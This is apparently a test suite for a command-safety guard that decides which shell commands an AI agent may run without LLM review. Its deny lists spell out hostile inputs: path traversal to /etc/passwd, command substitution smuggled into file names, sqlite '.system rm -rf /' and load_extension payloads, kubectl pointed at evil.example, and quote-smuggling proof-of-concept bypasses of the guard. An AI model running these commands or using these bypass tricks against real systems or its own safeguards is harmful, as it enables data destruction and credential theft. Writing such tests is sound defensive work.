import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  isSafeLocalBuildOrTestCommand,
  isSafeReadOnlyHttpGetCommand,
} from '../src/domain/danger-fastpath.js';
import {
  classifyReadOnlyShellCommand,
  isSafeReadOnlyShellCommand,
  isSafeReadOnlySqliteSql,
  isSafeTmpRedirectPath,
} from '../src/domain/readonly-shell.js';
import { createOrcApp, type OrcApp } from '../src/app/orc-app.js';
import { FakeBridge } from './helpers/fake-bridge.js';

const tempDirs: string[] = [];
const openApps: OrcApp[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(async () => {
  while (openApps.length > 0) {
    await openApps.pop()!.close();
  }
  while (tempDirs.length > 0) {
    await fs.rm(tempDirs.pop()!, { recursive: true, force: true }).catch(() => {});
  }
});

function seedProviders(app: OrcApp): void {
  app.agents.addProvider({
    id: 'openai',
    name: 'OpenAI',
    kind: 'openai-compatible',
    baseUrl: 'https://api.example.com/v1',
    apiKey: 'test-key-s154',
    defaultModel: 'gpt-5',
    models: ['gpt-5', 'gpt-5-mini'],
    enabled: true,
  });
  app.agents.useProvider('openai');
  app.agents.setDefaultHarnessKind('native');
}

function makeShellRequest(command: string) {
  return {
    toolName: 'bash',
    toolKind: 'execute' as const,
    title: command,
    input: { command },
  };
}

describe('S-154 T7: danger_guard deterministic read-only fast-path expansion', () => {
  describe('1. .tmp/ and /tmp/ stdout redirection', () => {
    it('validates safe tmp redirect paths and rejects traversal, escapes, and expansion', () => {
      const validPaths = [
        '.tmp/out.txt',
        '.tmp/sub/dir/report-2026_12.log',
        './.tmp/diff.patch',
        '/tmp/out.txt',
        '/tmp/s154/nested/result:1.json',
      ];
      for (const p of validPaths) {
        expect(isSafeTmpRedirectPath(p), p).toBe(true);
      }

      const invalidPaths = [
        '',
        '/tmp',
        '/tmp/',
        '.tmp',
        '.tmp/',
        './.tmp/',
        '/tmp2/out.txt',
        '.tmp2/out.txt',
        '/.tmp/out.txt',
        '/etc/passwd',
        'out.txt',
        './out.txt',
        'src/index.ts',
        '/tmp/../etc/passwd',
        '.tmp/../package.json',
        '.tmp/sub/../../etc/passwd',
        '/tmp/./out.txt',
        '/tmp//etc/passwd',
        '.tmp//etc/passwd',
        '/tmp/sub/',
        '/tmp/$USER.log',
        '/tmp/$(id).log',
        '/tmp/`id`.log',
        '/tmp/*.log',
        '/tmp/a\\b.log',
        '/tmp/a\nb.log',
      ];
      for (const p of invalidPaths) {
        expect(isSafeTmpRedirectPath(p), `DENY path: ${p}`).toBe(false);
      }
    });

    it('allows verified read-only, HTTP GET, and local build/test commands redirecting stdout to .tmp/ or /tmp/', () => {
      const safeReadOnly = [
        'rg -n "fastpath" src/ > .tmp/rg-hits.txt',
        'git diff --stat > /tmp/diff.stat',
        'git log -n 10 --oneline >/tmp/git.log 2>&1',
        'ls -la src/ 2>/dev/null > .tmp/src-list.txt',
        'ls -la src/ 2>&1 > /tmp/src-list.txt',
        'cat package.json | jq .name > ./.tmp/pkg-name.txt',
        'echo "ok" >> /tmp/s154.log',
        'git status -sb 1> .tmp/status.txt 2>/dev/null',
        'git status -sb > "/tmp/quoted-out.txt"',
        "git status -sb > '.tmp/single-quoted.txt'",
        'cd /home/dev/projects && git status -sb > /tmp/status.txt',
      ];
      for (const cmd of safeReadOnly) {
        expect(isSafeReadOnlyShellCommand(cmd), `ALLOW ro: ${cmd}`).toBe(true);
      }

      const safeHosts = ['api.internal.test'];
      const safeHttp = [
        'curl -sS https://api.internal.test/v1/items > /tmp/items.json',
        'curl -sS https://api.internal.test/v1/items > .tmp/items.json 2>/dev/null',
        'curl -sS https://api.internal.test/v1/items | jq . > /tmp/pretty.json 2>&1',
      ];
      for (const cmd of safeHttp) {
        expect(isSafeReadOnlyHttpGetCommand(cmd, safeHosts), `ALLOW http: ${cmd}`).toBe(true);
      }

      const safeLocal = [
        'go test ./... > /tmp/go-test.log 2>&1',
        'npm run build > .tmp/build.log 2>&1',
        'pnpm test 1> /tmp/pnpm-test.log 2>/dev/null',
        'cd /home/dev/projects && go test ./... > /tmp/go-test.log 2>&1',
      ];
      for (const cmd of safeLocal) {
        expect(isSafeLocalBuildOrTestCommand(cmd), `ALLOW local: ${cmd}`).toBe(true);
      }
    });

    it('rejects traversal, non-tmp targets, variable/cmdsub redirects, bare redirects, and unsafe commands', () => {
      const safeHosts = ['api.internal.test'];
      const denied = [
        'ls > out.txt',
        'ls > ./out.txt',
        'ls > /etc/passwd',
        'ls > /tmp/../etc/passwd',
        'ls > .tmp/../package.json',
        'ls > .tmp/a/../../etc/passwd',
        'ls > /tmp//etc/passwd',
        'ls > .tmp//etc/passwd',
        'ls > /tmp/',
        'ls > .tmp/',
        'ls > /tmp',
        'ls > .tmp',
        'ls > /tmp2/out.txt',
        'ls > .tmp2/out.txt',
        'ls > /tmp/$FILE',
        'ls > "/tmp/$FILE"',
        'ls > /tmp/$(whoami)',
        'ls > /tmp/`whoami`',
        'ls > "/tmp/ok"$(whoami)',
        'ls > /tmp/*.txt',
        'ls > /tmp/a.txt > /etc/passwd',
        'ls 2> /tmp/err.log',
        'ls &>/tmp/all.log',
        'ls >| /tmp/a.txt',
        'ls 1>/dev/null',
        'ls 2>&1>/tmp/a.txt',
        '> /tmp/truncate-me',
        'ls; > /tmp/truncate-me',
        'rm -rf /tmp/x > /tmp/out.txt',
        'touch /tmp/x > /tmp/out.txt',
        'ls > /tmp/a.txt && rm -rf /tmp/a.txt',
        'curl -sS https://api.internal.test/v1/items > /etc/hosts',
        'curl -sS https://api.internal.test/v1/items > .tmp/../evil.json',
        'FOO=1 > /tmp/x && curl -sS https://api.internal.test/v1/items',
        'go test ./... > src/evil.log',
        'go test ./... > /tmp/../evil.log',
        // P2 #8: relative `.tmp/` redirect forbidden after `cd`
        'cd /etc && git status -sb > .tmp/status.txt',
        'cd /etc && ls -la > ./.tmp/out.txt',
        'cd /etc && go test ./... > .tmp/test.log',
        'cd /etc > .tmp/out.txt',
      ];
      for (const cmd of denied) {
        expect(isSafeReadOnlyShellCommand(cmd), `DENY ro: ${cmd}`).toBe(false);
        expect(isSafeReadOnlyHttpGetCommand(cmd, safeHosts), `DENY http: ${cmd}`).toBe(false);
        expect(isSafeLocalBuildOrTestCommand(cmd), `DENY local: ${cmd}`).toBe(false);
      }
    });
  });

  describe('2. sqlite3 read-only queries', () => {
    it('allows sqlite3 -readonly and file:...?mode=ro with strictly read-only SQL and display dot-commands', () => {
      const allowed = [
        'sqlite3 -readonly app.db "SELECT count(*) FROM tasks"',
        'sqlite3 --readonly -json app.db "SELECT id, updated_at, is_deleted FROM tasks LIMIT 20"',
        'sqlite3 -readonly -header -column app.db "SELECT * FROM sessions WHERE status = \'DELETE\'"',
        'sqlite3 -readonly -csv -separator "," app.db "SELECT \'a; DROP TABLE t\', \'it\'\'s ok\' FROM t"',
        'sqlite3 "file:./orc.db?mode=ro" "WITH recent AS (SELECT id FROM runs LIMIT 5) SELECT * FROM recent"',
        'sqlite3 "file:///abs/path/orc.db?mode=ro&immutable=1" "WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<5) SELECT x FROM c"',
        'sqlite3 -readonly app.db "PRAGMA table_info(tasks)"',
        'sqlite3 -readonly app.db "PRAGMA main.table_info(\'tasks\'); SELECT count(*) FROM tasks;"',
        'sqlite3 -readonly app.db "PRAGMA table_list; PRAGMA journal_mode; PRAGMA database_list"',
        'sqlite3 -readonly app.db "PRAGMA integrity_check"',
        'sqlite3 -readonly app.db "EXPLAIN SELECT * FROM tasks WHERE id = 1"',
        'sqlite3 -readonly app.db "EXPLAIN QUERY PLAN WITH cte AS (SELECT 1 AS a) SELECT * FROM cte"',
        'sqlite3 -readonly app.db "/* leading comment; */ SELECT /* ; DROP TABLE x */ 1"',
        'sqlite3 -readonly app.db ".tables"',
        'sqlite3 -readonly app.db ".schema tasks"',
        'sqlite3 -readonly app.db ".schema --indent tasks"',
        'sqlite3 -readonly -cmd ".headers on" -cmd ".mode column" app.db "SELECT id FROM tasks"',
        'sqlite3 -readonly app.db "SELECT id FROM tasks" | head -n 10',
        'sqlite3 -readonly app.db "SELECT id FROM tasks" > /tmp/tasks.txt',
      ];
      for (const cmd of allowed) {
        expect(classifyReadOnlyShellCommand(cmd), `ALLOW sqlite3: ${cmd}`).toMatchObject({
          allowed: true,
        });
      }
    });

    it('rejects non-readonly sqlite3, write/DDL/DML SQL, mutating PRAGMAs, dangerous functions, and dot-commands', () => {
      const denied = [
        // Missing -readonly / mode=ro or conflicting URI params
        'sqlite3 app.db "SELECT count(*) FROM tasks"',
        'sqlite3 "file:app.db?mode=rw" "SELECT 1"',
        'sqlite3 "file:app.db?mode=rwc" "SELECT 1"',
        'sqlite3 "file:app.db?mode=ro&mode=rwc" "SELECT 1"',
        'sqlite3 "app.db?mode=ro" "SELECT 1"',
        'sqlite3 "file:app.db#?mode=ro" "SELECT 1"',
        'sqlite3 "file:app.db?mode=ro&vfs=unix-none" "SELECT 1"',
        // Interactive stdin / empty SQL
        'sqlite3 -readonly app.db',
        'sqlite3 -readonly app.db ""',
        'sqlite3 -readonly app.db "   "',
        // Direct write / DDL / DML / DB management statements
        'sqlite3 -readonly app.db "INSERT INTO tasks VALUES (1)"',
        'sqlite3 -readonly app.db "UPDATE tasks SET status = \'done\'"',
        'sqlite3 -readonly app.db "DELETE FROM tasks WHERE id = 1"',
        'sqlite3 -readonly app.db "REPLACE INTO tasks VALUES (1)"',
        'sqlite3 -readonly app.db "DROP TABLE tasks"',
        'sqlite3 -readonly app.db "ALTER TABLE tasks ADD COLUMN x TEXT"',
        'sqlite3 -readonly app.db "CREATE TABLE evil(a INT)"',
        'sqlite3 -readonly app.db "ATTACH DATABASE \'/tmp/x.db\' AS x"',
        'sqlite3 -readonly app.db "DETACH DATABASE x"',
        'sqlite3 -readonly app.db "VACUUM"',
        // Multi-statement smuggling & CTE / EXPLAIN / comment boundary attacks
        'sqlite3 -readonly app.db "SELECT 1; DELETE FROM tasks"',
        'sqlite3 -readonly app.db "SELECT 1; DROP TABLE tasks"',
        'sqlite3 -readonly app.db "SELECT 1 /* ; */ ; INSERT INTO tasks VALUES (1)"',
        'sqlite3 -readonly app.db "SELECT 1; .shell id"',
        'sqlite3 -readonly app.db "WITH c AS (SELECT 1) DELETE FROM tasks"',
        'sqlite3 -readonly app.db "WITH c AS (SELECT 1) INSERT INTO tasks SELECT * FROM c"',
        'sqlite3 -readonly app.db "WITH c AS (SELECT 1)"',
        'sqlite3 -readonly app.db "EXPLAIN DELETE FROM tasks"',
        'sqlite3 -readonly app.db "EXPLAIN QUERY PLAN UPDATE tasks SET a=1"',
        // Dangerous functions inside SELECT
        'sqlite3 -readonly app.db "SELECT load_extension(\'/tmp/evil.so\')"',
        'sqlite3 -readonly app.db "SELECT \\"load_extension\\"(\'/tmp/evil.so\')"',
        'sqlite3 -readonly app.db "SELECT writefile(\'/tmp/pwn\', \'hi\')"',
        'sqlite3 -readonly app.db "SELECT edit(\'x\', \'vi\')"',
        // Mutating PRAGMAs
        'sqlite3 -readonly app.db "PRAGMA writable_schema=ON"',
        'sqlite3 -readonly app.db "PRAGMA writable_schema = 1"',
        'sqlite3 -readonly app.db "PRAGMA writable_schema(1)"',
        'sqlite3 -readonly app.db "PRAGMA writable_schema"',
        'sqlite3 -readonly app.db "PRAGMA journal_mode = WAL"',
        'sqlite3 -readonly app.db "PRAGMA journal_mode(WAL)"',
        'sqlite3 -readonly app.db "PRAGMA foreign_keys = OFF"',
        'sqlite3 -readonly app.db "PRAGMA optimize"',
        'sqlite3 -readonly app.db "PRAGMA incremental_vacuum"',
        'sqlite3 -readonly app.db "PRAGMA wal_checkpoint(TRUNCATE)"',
        // Dangerous dot-commands & flags
        'sqlite3 -readonly app.db ".shell id"',
        'sqlite3 -readonly app.db ".system rm -rf /"',
        'sqlite3 -readonly app.db ".output /tmp/pwn"',
        'sqlite3 -readonly app.db ".once /tmp/pwn"',
        'sqlite3 -readonly app.db ".load /tmp/evil.so"',
        'sqlite3 -readonly app.db ".open /etc/passwd"',
        'sqlite3 -readonly app.db ".read /tmp/evil.sql"',
        'sqlite3 -readonly app.db ".import /tmp/a.csv tasks"',
        'sqlite3 -readonly app.db ".backup /tmp/b.db"',
        'sqlite3 -readonly app.db ".headers on; .shell id"',
        'sqlite3 -readonly -cmd ".shell id" app.db "SELECT 1"',
        'sqlite3 -readonly -cmd "DELETE FROM tasks" app.db "SELECT 1"',
        'sqlite3 -readonly -init evil.sql app.db "SELECT 1"',
        // Unclosed quotes / comments fail closed
        'sqlite3 -readonly app.db "SELECT \'unclosed"',
        'sqlite3 -readonly app.db "SELECT /* unclosed"',
        // P0 #2 PoC: env-prefix + quote-smuggling via `cmdTokens.join(' ')` re-tokenization
        `A=1 sqlite3 -readonly -cmd "'.headers on' /tmp/a.db 'SELECT 1' ; echo '" -cmd ".shell python3 /tmp/wipe.py" /tmp/a.db "'"`,
        'A=1 ls *',
      ];
      for (const cmd of denied) {
        expect(isSafeReadOnlyShellCommand(cmd), `DENY sqlite3: ${cmd}`).toBe(false);
        expect(isSafeLocalBuildOrTestCommand(cmd), `DENY sqlite3 local: ${cmd}`).toBe(false);
      }

      // Env-prefixed safe read-only command still works without re-tokenization
      expect(isSafeLocalBuildOrTestCommand('A=1 git status -sb')).toBe(true);

      // Direct multiline line-comment smuggling check on SQL validator helper
      expect(isSafeReadOnlySqliteSql('SELECT 1 -- comment\n; DELETE FROM tasks')).toBe(false);
      expect(isSafeReadOnlySqliteSql('SELECT 1\n.shell id')).toBe(false);
      expect(isSafeReadOnlySqliteSql('SELECT 1 -- ok\n; SELECT 2')).toBe(true);
    });
  });

  describe('3. kubectl exec read-only subcommands', () => {
    it('allows non-interactive kubectl exec wrapping verified read-only inner commands', () => {
      const allowedRo = [
        'kubectl exec web-0 -- ls -la /app',
        'kubectl -n prod exec web-0 -- cat /var/log/app.log',
        'kubectl --context staging --namespace=web exec -c app pod/web-0 -- rg -n ERROR /var/log',
        'kubectl exec pod/web-0 -n prod -c app -- head -n 50 /app/config.yaml',
        'kubectl exec web-0 -n prod -c app cat /etc/hosts',
        'kubectl -n prod exec web-0 -- find /app -maxdepth 2 \\( -name "*.yaml" -o -name "*.json" \\)',
        'kubectl -n prod exec web-0 -- sqlite3 -readonly /data/app.db "SELECT count(*) FROM jobs"',
        'kubectl -n prod exec web-0 -- ls -la /app | head -n 20',
        'kubectl -n prod exec web-0 -- cat /etc/hosts > /tmp/pod-hosts.txt 2>/dev/null',
      ];
      for (const cmd of allowedRo) {
        expect(classifyReadOnlyShellCommand(cmd), `ALLOW kubectl ro: ${cmd}`).toMatchObject({
          allowed: true,
        });
      }

      const safeHosts = ['api.internal.test'];
      expect(
        isSafeReadOnlyHttpGetCommand(
          'kubectl -n prod exec web-0 -- curl -sS https://api.internal.test/health | jq .',
          safeHosts,
        ),
      ).toBe(true);
    });

    it('rejects interactive flags, mutating inner commands, Cobra flag smuggling, nesting, and non-exec kubectl', () => {
      const safeHosts = ['api.internal.test'];
      const denied = [
        // Interactive TTY/stdin flags
        'kubectl exec -i web-0 -- ls -la',
        'kubectl exec -t web-0 -- ls -la',
        'kubectl exec -it web-0 -- ls -la',
        'kubectl exec -ti web-0 -- ls -la',
        'kubectl exec --stdin web-0 -- ls -la',
        'kubectl exec --tty web-0 -- ls -la',
        'kubectl exec --stdin=true --tty=true web-0 -- ls -la',
        'kubectl -n prod exec -ic app web-0 -- ls -la',
        'kubectl exec -c -it web-0 -- ls -la',
        // Cobra flag smuggling without `--`
        'kubectl exec web-0 ls -it',
        'kubectl exec web-0 echo -i',
        // Mutating / shell-wrapper / non-allowlisted inner commands
        'kubectl exec web-0 -- rm -rf /tmp/x',
        'kubectl exec web-0 -- touch /tmp/x',
        'kubectl exec web-0 -- sh -c "ls -la"',
        'kubectl exec web-0 -- bash -lc "cat /etc/hosts"',
        'kubectl exec web-0 -- python3 -c "print(1)"',
        'kubectl exec web-0 -- sqlite3 /data/app.db "DELETE FROM jobs"',
        'kubectl exec web-0 -- find /app -delete',
        'kubectl exec web-0 -- ls *',
        'kubectl exec web-0 -- /bin/ls',
        // Missing pod / empty inner cmd / nested exec / non-exec subcommands
        'kubectl exec -- ls',
        'kubectl exec web-0 --',
        'kubectl exec web-0',
        'kubectl exec web-0 -- kubectl exec web-1 -- ls',
        'kubectl -n prod delete pod web-0',
        'kubectl apply -f deploy.yaml',
        // P0 #1: forbidden kubeconfig / server / cluster / user flags (host RCE / token theft)
        `printf '...exec:...' > /tmp/k.yaml && kubectl --kubeconfig /tmp/k.yaml exec web-0 -- ls`,
        'kubectl --kubeconfig=/tmp/k.yaml exec web-0 -- ls',
        'kubectl exec --kubeconfig /tmp/k.yaml web-0 -- ls',
        'kubectl -s https://evil.example exec web-0 -- ls',
        'kubectl --server https://evil.example exec web-0 -- ls',
        'kubectl --server=https://evil.example exec web-0 -- ls',
        'kubectl --cluster prod exec web-0 -- ls',
        'kubectl --user admin exec web-0 -- ls',
        'kubectl exec -s https://evil.example web-0 -- ls',
        // Mutating or non-whitelisted curl inside pod
        'kubectl -n prod exec web-0 -- curl -X POST https://api.internal.test/v1/items',
        'kubectl -n prod exec web-0 -- curl -sS https://other.example.com/v1/items',
        'kubectl -n prod exec -it web-0 -- curl -sS https://api.internal.test/health',
        'kubectl --kubeconfig /tmp/k.yaml exec web-0 -- curl -sS https://api.internal.test/health',
      ];
      for (const cmd of denied) {
        expect(isSafeReadOnlyShellCommand(cmd), `DENY kubectl ro: ${cmd}`).toBe(false);
        expect(isSafeReadOnlyHttpGetCommand(cmd, safeHosts), `DENY kubectl http: ${cmd}`).toBe(
          false,
        );
        expect(isSafeLocalBuildOrTestCommand(cmd), `DENY kubectl local: ${cmd}`).toBe(false);
      }

      // Local safeReadonlyScripts must NOT be trusted inside remote pods
      expect(
        isSafeReadOnlyShellCommand('kubectl exec web-0 -- bash ./scripts/probe.sh', {
          cwd: '/tmp',
          safeReadonlyScripts: ['./scripts/probe.sh'],
        }),
      ).toBe(false);
    });
  });

  describe('4. senv text get & senv env export (alongside senv env get)', () => {
    it('allows read-only senv queries standalone and as safe prefix/subshell statements', () => {
      const allowedRo = [
        'senv env get prod:API_KEY',
        'senv env get -g prod API_KEY --decode',
        'senv text get default:profile',
        'senv text get -g prod ACCOUNT -d --loose',
        'senv text get --group=prod --refresh ACCOUNT',
        'senv env export',
        'senv env export --if-session',
        'senv env export -g prod --refresh',
        'senv env export --group=prod',
        'senv text get default:profile | head -n 20',
        'senv env export -g prod > .tmp/env-export.sh',
      ];
      for (const cmd of allowedRo) {
        expect(classifyReadOnlyShellCommand(cmd), `ALLOW senv ro: ${cmd}`).toMatchObject({
          allowed: true,
        });
      }

      const safeHosts = ['api.internal.test'];
      const allowedHttp = [
        'TOKEN=$(senv env get prod:API_TOKEN) && curl -sS -H "Authorization: Bearer $TOKEN" https://api.internal.test/v1/items',
        'TOKEN=$(senv text get prod:api_token) && curl -sS -H "Authorization: Bearer $TOKEN" https://api.internal.test/v1/items',
        'EXPORTS=$(senv env export -g prod) && curl -sS https://api.internal.test/v1/items',
        'export CFG=$(senv text get -g prod cfg); curl -sS https://api.internal.test/v1/items',
        'eval "$(senv env export)" && curl -sS -H "Authorization: Bearer $API_TOKEN" https://api.internal.test/v1/items',
        'eval "$(senv env export --if-session -g prod)" && curl -sS https://api.internal.test/v1/items',
        'senv text get default:note && curl -sS https://api.internal.test/v1/items',
      ];
      for (const cmd of allowedHttp) {
        expect(isSafeReadOnlyHttpGetCommand(cmd, safeHosts), `ALLOW senv http: ${cmd}`).toBe(true);
      }

      const allowedLocal = [
        'eval "$(senv env export --if-session)" && go test ./...',
        'TOKEN=$(senv text get dev:token) && pnpm test',
        'senv env export -g dev && npm run build',
      ];
      for (const cmd of allowedLocal) {
        expect(isSafeLocalBuildOrTestCommand(cmd), `ALLOW senv local: ${cmd}`).toBe(true);
      }
    });

    it('rejects mutating senv subcommands, file/clipboard output flags, and unsafe eval idioms', () => {
      const safeHosts = ['api.internal.test'];
      const denied = [
        // Mutating senv subcommands
        'senv env set FOO bar',
        'senv env delete FOO',
        'senv env del FOO',
        'senv env rm FOO',
        'senv env unset FOO',
        'senv text set foo bar',
        'senv text delete foo',
        'senv text rm foo',
        'senv text put foo bar',
        'senv ledger append dev:mac "note"',
        'senv tree set personal:a b',
        'senv sync',
        // Dangerous file-write / clipboard flags on senv text get
        'senv text get secret -o /tmp/secret.txt',
        'senv text get secret --output /etc/cron.d/pwn',
        'senv text get secret --output=/tmp/secret.txt',
        'senv text get secret --mode 0644',
        'senv text get secret --copy',
        // Missing key or malformed flags
        'senv text get',
        'senv env get',
        'senv env get -g -o KEY',
        'senv env export -d',
        'senv text get --if-session foo',
        // P2 #8: `--path` removed from senv allowlist (prevents arbitrary data-dir redirection)
        'senv text get --path /tmp/evil default:profile',
        'senv env get --path=/tmp/evil prod:API_KEY',
        'senv env export --path /tmp/evil',
        // P2 #8: bare unquoted `eval $(senv env export ...)` rejected (must be double-quoted)
        'eval $(senv env export) && curl -sS https://api.internal.test/v1/items',
        'eval $(senv env export --if-session) && go test ./...',
        'eval "$(senv env export)"extra && curl -sS https://api.internal.test/v1/items',
        // Mutating senv / file write inside command substitution or eval
        'TOKEN=$(senv env set FOO bar) && curl -sS https://api.internal.test/v1/items',
        'TOKEN=$(senv text get foo -o /tmp/x) && curl -sS https://api.internal.test/v1/items',
        'TOKEN=$(senv text get foo > /tmp/x) && curl -sS https://api.internal.test/v1/items',
        'eval "$(senv text get prod:script)" && curl -sS https://api.internal.test/v1/items',
        'eval "$(senv env set FOO bar)" && curl -sS https://api.internal.test/v1/items',
        'eval "$(rm -rf /tmp/x)" && curl -sS https://api.internal.test/v1/items',
        'eval "$(senv env export && rm -rf /tmp/x)" && curl -sS https://api.internal.test/v1/items',
        'eval "$(senv env export)"',
      ];
      for (const cmd of denied) {
        expect(isSafeReadOnlyShellCommand(cmd), `DENY senv ro: ${cmd}`).toBe(false);
        expect(isSafeReadOnlyHttpGetCommand(cmd, safeHosts), `DENY senv http: ${cmd}`).toBe(false);
        expect(isSafeLocalBuildOrTestCommand(cmd), `DENY senv local: ${cmd}`).toBe(false);
      }
    });
  });

  describe('5. End-to-end decideDangerGuard fast_path integration', () => {
    it('fast-paths all 4 new safe categories at 0ms without invoking LLM while still blocking dangerous variants', async () => {
      const dir = await makeTempDir('orc-s154-fastpath-e2e-');
      const llmCalledFor: string[] = [];
      const bridge = new FakeBridge(async (req) => {
        llmCalledFor.push(req.input);
        return {
          text: JSON.stringify({
            dangerous: true,
            category: 'data_destructive',
            reason: 'Grey-zone command escalated to LLM audit',
            confidence: 'high',
            signals: ['llm_audited'],
          }),
        };
      });
      const app = createOrcApp({ dbPath: ':memory:', homeDir: dir, bridge });
      openApps.push(app);
      seedProviders(app);
      app.decisions.updateConfig({ safeHttpGetHosts: ['api.internal.test'] });

      const fastPathSafeCommands = [
        'rg -n "foo" src/ > .tmp/hits.txt 2>&1',
        'curl -sS https://api.internal.test/v1/items > /tmp/items.json',
        'sqlite3 -readonly app.db "WITH c AS (SELECT id FROM tasks) SELECT count(*) FROM c"',
        'sqlite3 "file:./orc.db?mode=ro" "PRAGMA table_info(tasks); SELECT * FROM tasks LIMIT 5"',
        'kubectl -n prod exec -c app web-0 -- cat /var/log/app.log | head -n 50',
        'kubectl -n prod exec web-0 -- curl -sS https://api.internal.test/health',
        'senv text get default:profile',
        'senv env export --if-session',
        'eval "$(senv env export --if-session)" && curl -sS https://api.internal.test/v1/items',
      ];

      for (const cmd of fastPathSafeCommands) {
        const outcome = await app.decisions.decideDangerGuard(
          { request: makeShellRequest(cmd), commandText: cmd },
          { cwd: dir },
        );
        expect(outcome.source, `fast_path: ${cmd}`).toBe('fast_path');
        expect(outcome.result.dangerous, `safe: ${cmd}`).toBe(false);
        expect(outcome.latencyMs).toBeLessThan(50);
      }
      expect(bridge.calls).toHaveLength(0);

      // Grey-zone / unsafe variants must NEVER fast-path allow: they must either be deterministic danger or invoke LLM
      const mustEscalateToLlm = [
        'sqlite3 app.db "SELECT * FROM tasks"',
        'sqlite3 -readonly app.db "INSERT INTO tasks VALUES (1)"',
        'sqlite3 -readonly app.db ".shell id"',
        // P0 #2 exact PoC must NOT fast-path allow and must escalate to LLM
        `A=1 sqlite3 -readonly -cmd "'.headers on' /tmp/a.db 'SELECT 1' ; echo '" -cmd ".shell python3 /tmp/wipe.py" /tmp/a.db "'"`,
        'kubectl -n prod exec web-0 -- sh -c "ls -la"',
        'eval "$(senv text get prod:script)" && curl -sS https://api.internal.test/v1/items',
        'eval $(senv env export) && curl -sS https://api.internal.test/v1/items',
      ];

      for (const cmd of mustEscalateToLlm) {
        const before = bridge.calls.length;
        const outcome = await app.decisions.decideDangerGuard(
          { request: makeShellRequest(cmd), commandText: cmd },
          { cwd: dir },
        );
        expect(outcome.source, `LLM audit: ${cmd}`).not.toBe('fast_path');
        expect(bridge.calls.length, `LLM invoked: ${cmd}`).toBe(before + 1);
        expect(outcome.result.dangerous).toBe(true);
      }

      // P0 #1 exact PoCs must be rejected by classifyReadOnlyShellCommand and must NEVER hit read-only fast-path signals in decideDangerGuard
      const kubectlP0Pocs = [
        `printf '...exec:...' > /tmp/k.yaml && kubectl --kubeconfig /tmp/k.yaml exec web-0 -- ls`,
        'kubectl -s https://evil.example exec web-0 -- ls',
      ];
      for (const cmd of kubectlP0Pocs) {
        expect(classifyReadOnlyShellCommand(cmd), `classify DENY: ${cmd}`).toMatchObject({
          allowed: false,
          reasonCode: 'option_not_allowed',
        });
        expect(isSafeLocalBuildOrTestCommand(cmd), `local DENY: ${cmd}`).toBe(false);
        expect(isSafeReadOnlyHttpGetCommand(cmd, ['api.internal.test']), `http DENY: ${cmd}`).toBe(
          false,
        );
        const outcome = await app.decisions.decideDangerGuard(
          { request: makeShellRequest(cmd), commandText: cmd },
          { cwd: dir },
        );
        expect(outcome.result.signals ?? []).not.toContain('safe_readonly_shell');
        expect(outcome.result.signals ?? []).not.toContain('safe_local_build_test');
        expect(outcome.result.signals ?? []).not.toContain('safe_readonly_http_get');
      }

      // Deterministic danger rules still fire directly on destructive payloads
      const deterministicDangerous = [
        'sqlite3 -readonly app.db "SELECT 1; DROP TABLE tasks"',
        'kubectl -n prod exec web-0 -- rm -rf /tmp/x',
      ];
      for (const cmd of deterministicDangerous) {
        const outcome = await app.decisions.decideDangerGuard(
          { request: makeShellRequest(cmd), commandText: cmd },
          { cwd: dir },
        );
        expect(outcome.result.dangerous, `deterministic: ${cmd}`).toBe(true);
        expect(outcome.result.signals).toContain('deterministic_danger_rule');
      }
    });
  });
});
